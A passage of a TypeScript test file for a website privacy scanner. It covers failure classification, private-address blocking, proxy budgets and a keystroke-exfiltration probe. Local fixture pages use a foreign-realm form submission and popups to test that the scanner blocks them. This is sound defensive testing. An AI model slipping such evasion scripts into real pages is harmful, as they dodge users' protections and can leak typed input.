        scanSiteWithMeasurement(
          { url: "http://never-requested.test/", device: "desktop", gpcEnabled: false, consentMode: "observe" },
          { publicUrlAlreadyVerified: true, verifyPublicUrl: async () => undefined, scanBudgetSpentMsForTests: 46_000 }
        ),
      (error) =>
        error instanceof PublicScanError &&
        error.status === 503 &&
        error.failureCause === "service-error" &&
        error.message === SCAN_SETUP_TIMEOUT_MESSAGE
    );
  } finally {
    await closeSharedBrowserForTests();
  }
});

test("scanSite declares a navigation timeout the scanner's setup cut short as the scanner's", { timeout: 40_000 }, async () => {
  // 35 s of the 45 s budget are spent before setup, so the page gets at most
  // a 10 s window instead of the 30 s navigation timeout, and a stalled
  // upstream times it out. Before, that was the site's page-load-timeout.
  const upstream = createServer(() => undefined);
  await new Promise<void>((resolve) => upstream.listen(0, "127.0.0.1", () => resolve()));
  const address = upstream.address();
  assert.ok(address && typeof address === "object");
  try {
    await assert.rejects(
      () =>
        scanSiteWithMeasurement(
          { url: "http://stall.test/", device: "desktop", gpcEnabled: false, consentMode: "observe" },
          {
            publicUrlAlreadyVerified: true,
            verifyPublicUrl: async () => undefined,
            resolvePublicHost: async () => [{ address: "93.184.216.34", family: 4 }],
            connectProxyUpstreamForTests: () => connect(address.port, "127.0.0.1"),
            resolveCnameChain: async () => [],
            scanBudgetSpentMsForTests: 35_000
          }
        ),
      (error) =>
        error instanceof PublicScanError &&
        error.status === 503 &&
        error.failureCause === "service-error" &&
        error.message === NAVIGATION_WINDOW_CUT_MESSAGE
    );
  } finally {
    await closeSharedBrowserForTests();
    upstream.closeAllConnections();
    await new Promise<void>((resolve) => upstream.close(() => resolve()));
  }
});

test("a navigation failure is blamed on a private target only when the navigation hit the block", () => {
  const timeout = Object.assign(new Error("page.goto: Timeout 30000ms exceeded."), { name: "TimeoutError" });
  const reset = new Error("page.goto: net::ERR_CONNECTION_RESET at http://stall.test/");
  const navigation = new Set(["stall.test:80", "10.1.2.3:80"]);
  const loopbackProbe = { target: "https://127.0.0.1:45678/", reason: "non-public-address" } as const;
  const redirectHop = { target: "http://10.1.2.3/", reason: "non-public-address" } as const;

  // An unrelated page-initiated probe never turns a failure into a private target.
  assert.equal(classifyNavigationFailure(timeout, [loopbackProbe], navigation), "page-load-timeout");
  assert.equal(classifyNavigationFailure(reset, [loopbackProbe], navigation), "page-load-failed");
  // A block on the navigation chain does, unless the navigation timed out.
  assert.equal(classifyNavigationFailure(reset, [loopbackProbe, redirectHop], navigation), "private-target");
  assert.equal(classifyNavigationFailure(timeout, [redirectHop], navigation), "page-load-timeout");
  // Other proxy refusals on the navigation chain prove nothing about its network.
  assert.equal(
    classifyNavigationFailure(reset, [{ target: "http://10.1.2.3/", reason: "resolution-failed" }], navigation),
    "load-failed"
  );
  assert.equal(classifyNavigationFailure(reset, [], navigation), "page-load-failed");
});

test("a navigation failure is the site's only when the scanner can attribute it", () => {
  // The cause-less 502 used to carry every failure that was neither a
  // timeout nor a private block, including the scan proxy's own resolver
  // failures and traffic bound. Only a failure the scanner can attribute to
  // the site declares page-load-failed; the rest stay cause-less.
  const navigation = new Set(["site.test:443", "www.site.test:443"]);
  const netError = (code: string) => new Error(`page.goto: net::${code} at https://site.test/`);
  const hop = (reason: BlockedProxyTarget["reason"]) => ({ target: "https://www.site.test/", reason });
  const unrelated = (reason: BlockedProxyTarget["reason"]) => ({ target: "https://ads.test/", reason });

  // The site's own TLS, HTTP and connection failures, as August's 53 were.
  for (const code of [
    "ERR_HTTP2_PROTOCOL_ERROR",
    "ERR_CERT_COMMON_NAME_INVALID",
    "ERR_SSL_VERSION_OR_CIPHER_MISMATCH",
    "ERR_CONNECTION_CLOSED",
    "ERR_CERT_DATE_INVALID",
    "ERR_SSL_UNRECOGNIZED_NAME_ALERT",
    "ERR_EMPTY_RESPONSE",
    "ERR_CERT_AUTHORITY_INVALID",
    "ERR_TOO_MANY_REDIRECTS"
  ]) {
    assert.equal(classifyNavigationFailure(netError(code), [], navigation), "page-load-failed", code);
    // A refusal of a host the navigation never requested changes nothing.
    assert.equal(
      classifyNavigationFailure(netError(code), [unrelated("resolution-failed"), unrelated("resource-limit")], navigation),
      "page-load-failed",
      code
    );
  }

  // The proxy's tunnel failed: the site's only when the proxy recorded why,
  // and the reason is the site's answer.
  const tunnel = netError("ERR_TUNNEL_CONNECTION_FAILED");
  for (const reason of ["name-not-found", "upstream-failed", "invalid-upstream-response", "blocked-port"] as const) {
    assert.equal(classifyNavigationFailure(tunnel, [hop(reason)], navigation), "page-load-failed", reason);
  }
  assert.equal(classifyNavigationFailure(tunnel, [], navigation), "load-failed", "no recorded reason");
  assert.equal(classifyNavigationFailure(tunnel, [unrelated("upstream-failed")], navigation), "load-failed");
  assert.equal(classifyNavigationFailure(netError("ERR_PROXY_CONNECTION_FAILED"), [], navigation), "load-failed");

  // The scanner's own refusals of a navigation endpoint are never the site's,
  // whatever Chromium then reports, and even beside a refusal that is. A
  // socket error the scanner's own host raised is one of them.
  for (const reason of [
    "resolution-failed",
    "resource-limit",
    "invalid-target",
    "upgrade-blocked",
    "local-upstream-failure"
  ] as const) {
    assert.equal(classifyNavigationFailure(tunnel, [hop(reason)], navigation), "load-failed", reason);
    assert.equal(
      classifyNavigationFailure(netError("ERR_EMPTY_RESPONSE"), [hop("upstream-failed"), hop(reason)], navigation),
      "load-failed",
      reason
    );
  }

  // No network error at all: the browser or page closed, or Playwright
  // failed. Nothing names the site.
  assert.equal(
    classifyNavigationFailure(new Error("page.goto: Target page, context or browser has been closed"), [], navigation),
    "load-failed"
  );
  // Errors of the scanner's own machine, or Chromium's generic one.
  for (const code of ["ERR_FAILED", "ERR_INTERNET_DISCONNECTED", "ERR_NETWORK_CHANGED", "ERR_NAME_NOT_RESOLVED", "ERR_BLOCKED_BY_CLIENT"]) {
    assert.equal(classifyNavigationFailure(netError(code), [], navigation), "load-failed", code);
  }
  // The scanner's own route aborted the navigation, or the proxy's record
  // may be missing a refusal.
  const reset = netError("ERR_CONNECTION_RESET");
  assert.equal(classifyNavigationFailure(reset, [], navigation, { scannerAbortedNavigation: true }), "load-failed");
  assert.equal(classifyNavigationFailure(reset, [], navigation, { proxyRecordIncomplete: true }), "load-failed");
  assert.equal(
    classifyNavigationFailure(reset, [], navigation, { scannerAbortedNavigation: false, proxyRecordIncomplete: false }),
    "page-load-failed"
  );
});

test("a navigation that became a download is the site's answer, whatever else the visit recorded", () => {
  // Playwright rejects a navigation whose answer became a download with no
  // net:: code, which used to fall into the cause-less failure. The site
  // answered; the answer is the same every time.
  const navigation = new Set(["site.test:443"]);
  const download = new Error("page.goto: Download is starting\nCall log:\n  - navigating to \"https://site.test/policy.pdf\"");
  assert.equal(classifyNavigationFailure(download, [], navigation), "page-is-download");
  // A download still streaming through the proxy can trip a byte budget
  // before the failure is read, and a refusal of the navigation chain the
  // scanner owns says nothing against an answer that arrived.
  assert.equal(
    classifyNavigationFailure(download, [{ target: "https://site.test/", reason: "resource-limit" }], navigation, {
      proxyRecordIncomplete: true
    }),
    "page-is-download"
  );
  // A timeout or a private-address block of the navigation still decides first.
  const timeout = Object.assign(new Error("page.goto: Timeout 30000ms exceeded."), { name: "TimeoutError" });
  assert.equal(classifyNavigationFailure(timeout, [], navigation), "page-load-timeout");
  assert.equal(
    classifyNavigationFailure(download, [{ target: "https://site.test/", reason: "non-public-address" }], navigation),
    "private-target"
  );
  // Without Playwright's download words, a failure with no network error is
  // still nothing the scanner can attribute.
  assert.equal(classifyNavigationFailure(new Error("page.goto: Target page, context or browser has been closed"), [], navigation), "load-failed");
});

test("only the route guard's target verdicts on a navigation are rethrown as the gate's answer", () => {
  // The guard re-runs the public-host check at request time. Its verdicts
  // about the target are the gate's own subject refusals; everything else it
  // refuses stays the scanner's abort.
  for (const error of [
    new PublicScanError("Local and private network targets are blocked.", 400, "private-target"),
    new PublicScanError("The host could not be resolved to a public address.", 400, "target-unreachable"),
    new PublicUrlDnsTimeoutError(5_000),
    new PublicScanError("The host resolved to more than 64 addresses, which this scanner will not verify.", 400, "address-fanout-target")
  ]) {
    assert.equal(navigationGuardRefusal(error), error, String(error.failureCause));
  }
  for (const error of [
    new PublicUrlDnsUnavailableError("EAI_AGAIN"),
    new PublicScanError("Only standard HTTP and HTTPS ports can be scanned.", 400, "invalid-url"),
    new PublicScanError("The scanner could not complete this request.", 503, "service-error"),
    new Error("resolved to a private address"),
    undefined
  ]) {
    assert.equal(navigationGuardRefusal(error), null, String(error));
  }
});

test("decideRoutedRequest hands the verification error to its caller on a fresh and on a shared check", async () => {
  const warnings = new ScanWarningCollector();
  const requestBudget = new ScanRequestBudget(warnings);
  const publicHostChecks = new Map<string, Promise<void>>();
  const refusal = new PublicScanError("Local and private network targets are blocked.", 400, "private-target");
  let release: () => void = () => assert.fail("verification did not start");
  const gate = new Promise<void>((resolve) => {
    release = resolve;
  });
  const seen: unknown[] = [];
  const options = {
    page: routePage,
    targetUrl: new URL("https://example.com/"),
    warnings,
    requestBudget,
    publicHostChecks,
    verifyPublicUrl: async () => {
      await gate;
      throw refusal;
    },
    onVerificationRefused: (error: unknown) => seen.push(error)
  };
  const first = decideRoutedRequest({ ...options, request: routeRequest({ url: "https://example.com/" }) });
  const shared = decideRoutedRequest({ ...options, request: routeRequest({ url: "https://example.com/again" }) });
  release();
  assert.deepEqual(await Promise.all([first, shared]), [
    { action: "abort", blockedByShields: false },
    { action: "abort", blockedByShields: false }
  ]);
  assert.deepEqual(seen, [refusal, refusal]);
  // A request the guard refuses before any verification reports nothing.
  seen.length = 0;
  assert.deepEqual(
    await decideRoutedRequest({ ...options, request: routeRequest({ url: "ftp://example.com/file" }) }),
    { action: "abort", blockedByShields: false }
  );
  assert.deepEqual(seen, []);
});

test("the proxy record is incomplete once a budget refused a stream or the examples list filled", () => {
  const sound: PublicScanProxyDiagnostics = {
    invalidUpstreamResponseCount: 0,
    trafficBudget: {
      name: "proxy-traffic",
      family: "requests",
      transactionLimit: 2_000,
      transactionsSeen: 3,
      uniqueTargetLimit: 256,
      uniqueTargetsSeen: 2,
      captureLoss: null
    },
    responseByteBudget: {
      name: "response-bytes",
      family: "requests",
      limitBytes: 10,
      forwardedBytes: 1,
      remainingBytes: 9,
      limitReached: false,
      captureLoss: null
    },
    uploadByteBudget: {
      name: "request-upload",
      family: "requests",
      limitBytes: 10,
      forwardedBytes: 0,
      remainingBytes: 10,
      limitReached: false,
      captureLoss: null
    }
  };
  assert.equal(proxyRecordIncomplete(sound, []), false);
  const loss = { family: "requests", phaseId: null, kind: "cap", count: 1 } as const;
  assert.equal(
    proxyRecordIncomplete({ ...sound, trafficBudget: { ...sound.trafficBudget, captureLoss: { ...loss, detail: "proxy-traffic" } } }, []),
    true
  );
  assert.equal(
    proxyRecordIncomplete({ ...sound, responseByteBudget: { ...sound.responseByteBudget, captureLoss: { ...loss, detail: "response-bytes" } } }, []),
    true
  );
  assert.equal(
    proxyRecordIncomplete({ ...sound, uploadByteBudget: { ...sound.uploadByteBudget, captureLoss: { ...loss, detail: "request-upload" } } }, []),
    true
  );
  const block = { target: "https://ads.test/", reason: "upstream-failed" } as const;
  assert.equal(proxyRecordIncomplete(sound, Array(MAX_RECORDED_PROXY_BLOCKS - 1).fill(block)), false);
  assert.equal(proxyRecordIncomplete(sound, Array(MAX_RECORDED_PROXY_BLOCKS).fill(block)), true);
});

test("proxy endpoints compare host and port under each URL's own default port", () => {
  // A 443 CONNECT is labelled without a port; a CONNECT to any other port keeps
  // it under an https:// label whatever the tunnel carries.
  assert.equal(proxyEndpointKey("https://Example.com/"), "example.com:443");
  assert.equal(proxyEndpointKey("https://example.com:443/path?q=1"), "example.com:443");
  assert.equal(proxyEndpointKey("http://example.com/"), "example.com:80");
  assert.equal(proxyEndpointKey("https://127.0.0.1:80/"), "127.0.0.1:80");
  assert.equal(proxyEndpointKey("ws://127.0.0.1/"), "127.0.0.1:80");
  assert.equal(proxyEndpointKey("wss://[::1]/"), "[::1]:443");
  assert.notEqual(proxyEndpointKey("https://127.0.0.1:45678/"), proxyEndpointKey("http://127.0.0.1/"));
  assert.equal(proxyEndpointKey("unknown"), null);
  assert.equal(proxyEndpointKey("data:text/html,x"), null);
});

test("frozen Shields facts stay commensurable when a straggler lands after the boundary", () => {
  // The r2 evaluator refuses a run unless
  // requestsActuallyBlocked <= requestsMatched <= requestsEvaluated, and a
  // refused run is a failed scan, not a degraded report. The route counters are
  // snapshotted the instant the passive load settles, so a match recounted from
  // a request recorded into the passive phase AFTER that instant would be
  // measured against a denominator that never saw it. The same holds for a
  // request recorded before that instant but classified after it.
  const boundaryCounters = { requestsEvaluated: 2, requestsMatched: 2, requestsActuallyBlocked: 0 };
  // Id 5 was recorded at the boundary but not yet classified, so only 1 and 2
  // are in the classified set.
  const boundaryClassifiedRequestIds = new Set([1, 2]);
  const retainedRequests = [
    { id: 1, phaseId: 0, blockedByShields: true },
    { id: 2, phaseId: 0, blockedByShields: true },
    // Straggler: same phase, recorded after the snapshot.
    { id: 3, phaseId: 0, blockedByShields: true },
    // Later phases never belong to a passive-load fact at all.
    { id: 4, phaseId: 1, blockedByShields: true },
    // Straggler: recorded before the snapshot, matched after it.
    { id: 5, phaseId: 0, blockedByShields: true }
  ];

  const classification = freezePassiveShieldsFacts({
    boundaryCounters,
    retainedRequests,
    passivePhaseId: 0,
    boundaryClassifiedRequestIds,
    blockingEnabled: false
  });
  assert.deepEqual(classification, { requestsEvaluated: 2, requestsMatched: 2, requestsActuallyBlocked: 0 });
  assert.equal(classification.requestsMatched <= classification.requestsEvaluated, true);

  // A blocking arm reads the route counters directly: its matched requests were
  // removed, so there is nothing retained to recount.
  const blocking = freezePassiveShieldsFacts({
    boundaryCounters: { requestsEvaluated: 9, requestsMatched: 4, requestsActuallyBlocked: 4 },
    retainedRequests,
    passivePhaseId: 0,
    boundaryClassifiedRequestIds,
    blockingEnabled: true
  });
  assert.deepEqual(blocking, { requestsEvaluated: 9, requestsMatched: 4, requestsActuallyBlocked: 4 });
});

test("a fingerprint API seen only in the passive read is kept, not dropped", () => {
  // The observer's counters are cumulative, so the final read normally covers
  // everything the passive read saw. It does not when a frame stops being
  // readable before the end of the visit, and iterating only finalEvents then
  // discarded a call the scanner had already recorded, turning observed
  // evidence into an absence.
  const passive = [
    { api: "CanvasRenderingContext2D.fillText", count: 3 },
    { api: "AudioContext.createOscillator", count: 2 }
  ];
  const final = [{ api: "CanvasRenderingContext2D.fillText", count: 5 }];

  const attributed = phaseAwareFingerprintEvents(final, passive, 0, 1);
  assert.deepEqual(
    [...attributed].sort((left, right) => left.api.localeCompare(right.api) || left.phaseId - right.phaseId),
    [
      { api: "AudioContext.createOscillator", count: 2, phaseId: 0 },
      { api: "CanvasRenderingContext2D.fillText", count: 3, phaseId: 0 },
      { api: "CanvasRenderingContext2D.fillText", count: 2, phaseId: 1 }
    ].sort((left, right) => left.api.localeCompare(right.api) || left.phaseId - right.phaseId)
  );

  // A passive read that the final read fully covers is unchanged.
  assert.deepEqual(phaseAwareFingerprintEvents(final, [{ api: final[0].api, count: 5 }], 0, 1), [
    { api: "CanvasRenderingContext2D.fillText", count: 5, phaseId: 0 }
  ]);
});

test("a page that never goes quiet is not recorded as a failed navigation", async () => {
  const scanner = await readFile(path.join(process.cwd(), "lib/scanner.ts"), "utf8");

  // waitForLoadState("networkidle") timing out means the page is STILL WORKING.
  // The navigation itself already succeeded, because a failed goto throws long
  // before this point. Recording it as an unsettled navigation made the
  // evaluator emit navigation-timeout and fail the entire run, which is what
  // turned a third of all scans of ordinary dynamic sites into failed reports
  // and discarded every observation they had already made.
  assert.doesNotMatch(
    scanner,
    /navigationSettled = false/,
    "not reaching network idle must never be recorded as a failed navigation"
  );
  assert.match(scanner, /const navigationSettled = true;/);

  // The fact itself is still published: the reason the counts are a lower
  // bound has to reach the reader.
  assert.match(scanner, /warnings\.add\("The page did not reach network idle before the scan window ended\."\)/);
});

test("a navigation timeout is recognized by class, not by a substring of the target URL", () => {
  // Playwright embeds the full target URL in navigation error text, so a bare
  // message substring match turned every refused or failed load of a URL
  // containing "timeout" into a fake 504, hiding the real failure reason.
  const playwrightTimeout = new Error("page.goto: Timeout 30000ms exceeded.");
  playwrightTimeout.name = "TimeoutError";
  assert.equal(isTimeoutError(playwrightTimeout), true);
  assert.equal(isTimeoutError(new Error('page.goto: Timeout 30000ms exceeded.\nCall log:\n navigating to "https://example.com/"')), true);

  for (const message of [
    'page.goto: net::ERR_CONNECTION_REFUSED at https://example.com/timeout-test',
    'page.goto: net::ERR_CERT_AUTHORITY_INVALID at https://timeout.example.com/',
    'page.goto: net::ERR_ABORTED at https://example.com/?redirect=/timeouts/'
  ]) {
    assert.equal(isTimeoutError(new Error(message)), false, message);
  }

  assert.equal(isTimeoutError("Timeout 30000ms exceeded"), false);
  assert.equal(isTimeoutError(null), false);
});

test("a passive fingerprint observation survives a final read that lost a frame", () => {
  // The observer's counters are cumulative, so the final read normally covers
  // the passive one. When a frame stops being readable mid-visit its counter
  // drops out, and clamping the passive count to the smaller final count threw
  // away calls the scanner had already recorded, publishing the smaller number
  // as a complete measurement.
  const attributed = phaseAwareFingerprintEvents(
    [{ api: "canvas.toDataURL", count: 3 }] as never,
    [{ api: "canvas.toDataURL", count: 10 }] as never,
    1,
    2
  );

  assert.deepEqual(attributed, [{ api: "canvas.toDataURL", count: 10, phaseId: 1 }]);

  // The ordinary cumulative case is unchanged: the passive share stays on the
  // passive phase and only the genuine increment moves to the final phase.
  assert.deepEqual(
    phaseAwareFingerprintEvents(
      [{ api: "canvas.toDataURL", count: 10 }] as never,
      [{ api: "canvas.toDataURL", count: 3 }] as never,
      1,
      2
    ),
    [
      { api: "canvas.toDataURL", count: 3, phaseId: 1 },
      { api: "canvas.toDataURL", count: 7, phaseId: 2 }
    ]
  );
});

test("a privacy policy read counts only when the collector read it in full, even one that fills the character cap", () => {
  // The collector returns JSON.stringify({ value, truncated }), whose envelope
  // alone costs 29 characters. Bounding that wire at the character cap plus a
  // flat 128 left 99 characters for escape expansion, and a policy page long
  // enough to reach the cap carries thousands of newlines that each cost two
  // wire characters. A complete 2xx read of exactly the cap was thrown away
  // and published as a load failure, so it must still survive its escapes.
  const line = `${"a".repeat(126)}\n`;
  const capped = line.repeat(Math.ceil(MAX_POLICY_TEXT_CHARS / line.length)).slice(0, MAX_POLICY_TEXT_CHARS);
  assert.equal(capped.length, MAX_POLICY_TEXT_CHARS);
  const wire = JSON.stringify({ value: capped, truncated: false });
  assert.ok(wire.length > MAX_POLICY_TEXT_CHARS + 128, "the fixture must outgrow the flat wire allowance");
  assert.equal(boundedPolicyTextFromWire(wire), capped);

  // A read the collector cut short, at the character cap or at its node bound
  // whatever its length, kept the cut text through policy-text-cross-check@11
  // and published the companies named past the cut as ones the policy does
  // not name. It is no policy text now, and neither is a wire that does not
  // say it was read in full.
  assert.equal(boundedPolicyTextFromWire(JSON.stringify({ value: capped, truncated: true })), "");
  assert.equal(
    boundedPolicyTextFromWire(JSON.stringify({ value: "b".repeat(MAX_POLICY_TEXT_CHARS), truncated: true })),
    ""
  );
  const nodeCut = "We collect the details you give us. ".repeat(2_500);
  assert.ok(nodeCut.length < MAX_POLICY_TEXT_CHARS, "a node-bound cut can be any length");
  assert.equal(boundedPolicyTextFromWire(JSON.stringify({ value: nodeCut, truncated: true })), "");
  assert.equal(boundedPolicyTextFromWire(JSON.stringify({ value: nodeCut })), "");
  assert.equal(boundedPolicyTextFromWire(JSON.stringify({ value: nodeCut, truncated: "false" })), "");
  assert.equal(boundedPolicyTextFromWire(JSON.stringify({ value: nodeCut, truncated: false })), nodeCut);
});

test("the widened policy wire allowance still enforces the character cap", () => {
  // Widening the wire bound must not become a way past the cap itself: the
  // value length is the check that binds, and a wire far too large to hold a
  // capped value is still refused before it is parsed.
  const overCap = JSON.stringify({ value: "a".repeat(MAX_POLICY_TEXT_CHARS + 1), truncated: false });
  assert.ok(overCap.length < MAX_POLICY_TEXT_CHARS * 6 + 128, "the over-cap fixture must reach the parse");
  assert.equal(boundedPolicyTextFromWire(overCap), "");

  assert.equal(boundedPolicyTextFromWire("x".repeat(MAX_POLICY_TEXT_CHARS * 6 + 129)), "");
  assert.equal(boundedPolicyTextFromWire(null), "");
  assert.equal(boundedPolicyTextFromWire("not json"), "");
  assert.equal(boundedPolicyTextFromWire(JSON.stringify({ truncated: true })), "");
});

test("a policy page's text without closed panels counts only when it was read in full", () => {
  // The hub rule measures a privacy hub's prose outside its closed panels. A
  // partial read could undercount a policy's prose and withhold it, so a read
  // cut short by a bound, or one the collector could not make, is no such
  // text at all and the rule falls back to the page's whole text.
  assert.equal(boundedTextWithoutClosedPanelsFromWire(JSON.stringify({ value: "Shown text.", truncated: false })), "Shown text.");
  assert.equal(boundedTextWithoutClosedPanelsFromWire(JSON.stringify({ value: "", truncated: false })), "");
  assert.equal(boundedTextWithoutClosedPanelsFromWire(JSON.stringify({ value: "Shown text.", truncated: true })), null);
  // The collector's own failure wire: no rendering check could run.
  assert.equal(boundedTextWithoutClosedPanelsFromWire(JSON.stringify({ value: "", truncated: true })), null);
  assert.equal(boundedTextWithoutClosedPanelsFromWire(JSON.stringify({ value: "Shown text." })), null);
  assert.equal(boundedTextWithoutClosedPanelsFromWire(JSON.stringify({ truncated: false })), null);
  assert.equal(boundedTextWithoutClosedPanelsFromWire(null), null);
  assert.equal(boundedTextWithoutClosedPanelsFromWire("not json"), null);
  assert.equal(
    boundedTextWithoutClosedPanelsFromWire(JSON.stringify({ value: "a".repeat(MAX_POLICY_TEXT_CHARS + 1), truncated: false })),
    null
  );
  assert.equal(boundedTextWithoutClosedPanelsFromWire("x".repeat(MAX_POLICY_TEXT_CHARS * 6 + 129)), null);
  const line = `${"a".repeat(126)}\n`;
  const capped = line.repeat(Math.ceil(MAX_POLICY_TEXT_CHARS / line.length)).slice(0, MAX_POLICY_TEXT_CHARS);
  assert.equal(boundedTextWithoutClosedPanelsFromWire(JSON.stringify({ value: capped, truncated: false })), capped);
});

test("a probe that throws after typing still discloses the fields it typed into", async () => {
  // The keystroke probe types a synthetic sentinel into real form fields, and
  // the requests that typing provokes stay in the retained request log. If the
  // probe then fails, the report must still say the scanner provoked them;
  // otherwise the scan publishes its own traffic as the site's.
  //
  // The failure that reaches this path is typeSentinelIntoFields itself
  // rejecting mid-loop: its per-field work is wrapped in a catch, but the
  // `elementHandle()` call that selects the next candidate is not. The
  // disclosure therefore has to come from the live counter the typing loop
  // advances, not from the resolved return value, which never arrives.
  const makeHandle = () => ({
    async isVisible() {
      return true;
    },
    async evaluate<Arg>(callback: (element: HTMLElement, arg: Arg) => unknown, arg: Arg) {
      const element = {
        tagName: "INPUT",
        isContentEditable: false,
        getAttribute: () => "text",
        blur: () => true
      } as unknown as HTMLElement;
      Object.defineProperty(globalThis, "probe-throw-collector", {
        configurable: true,
        value: {
          fieldType: () => "text",
          focusForProbe: () => true,
          sentinelPresent: () => true,
          blur: () => true
        }
      });
      try {
        return callback(element, arg);
      } finally {
        Reflect.deleteProperty(globalThis, "probe-throw-collector");
      }
    },
    async focus() {},
    async type() {},
    async dispose() {}
  });

  const TYPED_BEFORE_FAILURE = 3;
  const page = {
    url: () => "https://www.example.com/form",
    on: () => undefined,
    off: () => undefined,
    async waitForTimeout() {},
    locator: () => ({
      count: async () => TYPED_BEFORE_FAILURE + 2,
      nth: (index: number) => ({
        async elementHandle() {
          // Candidate selection is the one await outside the per-field catch,
          // so this is the real escape hatch that produces the failure.
          if (index >= TYPED_BEFORE_FAILURE) {
            throw new Error("execution context destroyed while selecting a field");
          }
          return makeHandle();
        }
      })
    })
  };

  const warnings = new ScanWarningCollector();
  const lifecycle: KeystrokeProbeLifecycle = {
    cancelled: false,
    typedFieldCount: 0,
    stopCapture: () => undefined
  };

  const outcome = await probeKeystrokeExfiltration(
    page as unknown as Parameters<typeof probeKeystrokeExfiltration>[0],
    "https://www.example.com/form",
    "www.example.com",
    Date.now(),
    warnings,
    "probe-throw-collector",
    lifecycle
  );

  assert.equal(outcome.status, "partial");
  assert.equal(
    lifecycle.typedFieldCount,
    TYPED_BEFORE_FAILURE,
    "the typing loop must have advanced the live counter before the throw"
  );

  const disclosure = warnings.list.find((warning) =>
    /typed a synthetic test value/.test(warning)
  );
  assert.ok(
    disclosure,
    "a probe that typed into fields must disclose it even when it then failed"
  );
  assert.match(disclosure, new RegExp(`${TYPED_BEFORE_FAILURE} form fields`));
});


test("the scanner blocks probe-triggered foreign-realm form navigation and auxiliary page requests", { timeout: 30_000 }, async () => {
  const submitted: string[] = [];
  const upstream = createServer((request, response) => {
    if (request.url?.includes("submitted") || request.url?.includes("popup")) submitted.push(request.url);
    response.writeHead(200, { "content-type": "text/html; charset=utf-8" });
    response.end(`<!doctype html><title>Probe navigation fixture</title>
      <form action="/submitted"><input id="field"></form><iframe id="realm" src="about:blank"></iframe>
      <script>field.addEventListener('blur', () => {
        realm.contentWindow.HTMLFormElement.prototype.submit.call(document.forms[0]);
        window.open('/popup', '_blank');
      });</script>`);
  });
  await new Promise<void>(resolve => upstream.listen(0, "127.0.0.1", resolve));
  const address = upstream.address();
  assert.ok(address && typeof address === "object");
  try {
    const { result, measurement } = await scanSiteWithMeasurement(
      { url: "http://probe-navigation.test/", device: "desktop", gpcEnabled: false, consentMode: "observe" },
      { publicUrlAlreadyVerified: true, verifyPublicUrl: async () => undefined,
        resolvePublicHost: async () => [{ address: "93.184.216.34", family: 4 }],
        connectProxyUpstreamForTests: () => connect(address.port, "127.0.0.1"), resolveCnameChain: async () => [] }
    );
    assert.deepEqual(submitted, []);
    assert.ok(measurement?.measurement.qualityFacts.captureLoss.some(loss => loss.family === "requests" && loss.kind === "dropped"));
    assert.ok(result.warnings.some(warning => warning.includes("native form submission blocked")));
    assert.ok(result.warnings.every(warning => !warning.includes("including unload")));
    // The scanner's own block of the main-frame submission must not read as the
    // page leaving the subject. The default abort code commits an error page in
    // place of the document, which discarded the whole probe, published the
    // subject-loss warning and censored fingerprinting for a block the scanner
    // itself made.
    const activePhase = measurement.measurement.phases.find(phase => phase.kind === "active-probe");
    assert.ok(activePhase);
    assert.ok(measurement.measurement.qualityFacts.captureLoss.some(loss =>
      loss.family === "requests" && loss.kind === "dropped" && loss.phaseId === activePhase.phaseId
    ));
    assert.ok(measurement.measurement.qualityFacts.captureLoss.every(loss =>
      loss.family !== "fingerprinting" || loss.phaseId !== activePhase.phaseId
    ));
    assert.equal(measurement.measurement.detectors["keystroke-exfiltration"].status, "complete");
    assert.ok(result.warnings.every(warning => !warning.includes("left the recorded site before or during the active input probe")));
    assert.ok(result.warnings.some(warning => warning.includes("Observed requests during typing")));
    // With the page kept, the blocked submission must still leave the log. The
    // v1 URL of this .test host is redacted, so match the phase and the
    // document count rather than the path.
    assert.deepEqual(measurement.evidence.requests.filter(request => request.phaseId === activePhase.phaseId), []);
    assert.equal(result.requests.filter(request => request.resourceType === "document").length, 1);
    // The stopped first-party submission carried nothing to a third party, so
    // the keystroke claim stands on both wires, but its lost request coverage
    // censors the request family on v1 as it does on r2.
    assert.equal(result.warnings.filter(warning => warning === KEYSTROKE_PROBE_NAVIGATION_STOPPED_WARNING).length, 1);
    assert.equal(result.warnings.includes(KEYSTROKE_PROBE_REQUEST_UNREAD_WARNING), false);
    const v1Facts = buildReportFacts(viewFromV1Report(redactScanResultV1(result).report)).display;
    assert.equal(v1Facts.claims["keystroke-exfiltration"].allowed, true);
    assert.equal(v1Facts.evidence.requests.state, "censored");
    assert.equal(v1Facts.claims["third-party-services"].allowed, false);
    // The popup the blur opened is a page the context route blocks, which r2
    // records as lost request coverage in the probe's phase as in any other.
    assert.equal(result.warnings.filter(warning => warning === AUXILIARY_PAGE_REQUESTS_BLOCKED_WARNING).length, 1);
  } finally {
    await closeSharedBrowserForTests();
    await new Promise<void>(resolve => upstream.close(() => resolve()));
  }
});

test("a page that opened a new window withholds on v1 each claim r2 withholds for its blocked requests", { timeout: 30_000 }, async () => {
  // The context route blocks every request of a page the visit opens, and r2
  // records each one as a dropped requests-family loss. v1 had no record of
  // it, so its readers read the request log as complete, benchmarked the
  // visit's third-party services and kept it in the corpus population.
  const reachedPopup: string[] = [];
  const policyOpened: string[] = [];
  const upstream = createServer((request, response) => {
    if (request.url?.startsWith("/popup")) reachedPopup.push(request.url);
    if (request.url?.startsWith("/opened")) {
      policyOpened.push(request.url);
      response.writeHead(204);
      response.end();
      return;
    }
    if (request.url?.startsWith("/t.js")) {
      response.writeHead(200, { "content-type": "text/javascript" });
      response.end("void 0;");
      return;
    }
    response.writeHead(200, { "content-type": "text/html; charset=utf-8" });
    // The policy page is read after the request log is frozen, so a window it
    // opens is blocked without being counted against the visit.
    if (request.url?.startsWith("/privacy")) {
      response.end(`<!doctype html>
        <title>Privacy Policy</title>
        <p>We do not sell your personal information.</p>
        <script>navigator.sendBeacon("/opened?" + (window.open("/popup-from-policy", "_blank") ? "yes" : "no"));</script>`);
      return;
    }
    if (request.headers.host?.startsWith("www.policy-popup.com")) {
      response.end(`<!doctype html>
        <title>Policy popup origin</title>
        <script src="http://tracker.example.net/t.js"></script>
        <a href="/privacy">Privacy Policy</a>`);
      return;
    }
    response.end(`<!doctype html>
      <title>Popup origin</title>
      <script src="http://tracker.example.net/t.js"></script>
      <script>window.open("/popup", "_blank");</script>`);
  });
  await new Promise<void>((resolve, reject) => {
    upstream.once("error", reject);
    upstream.listen(0, "127.0.0.1", resolve);
  });
  const address = upstream.address();
  assert.ok(address && typeof address === "object");
  // r2 needs the consent-banner detector to have run; observe mode runs it
  // only as the flag-gated visibility read.
  const previousConsentVerification = process.env.SITE_BEHAVIOR_LAB_CONSENT_VERIFICATION;
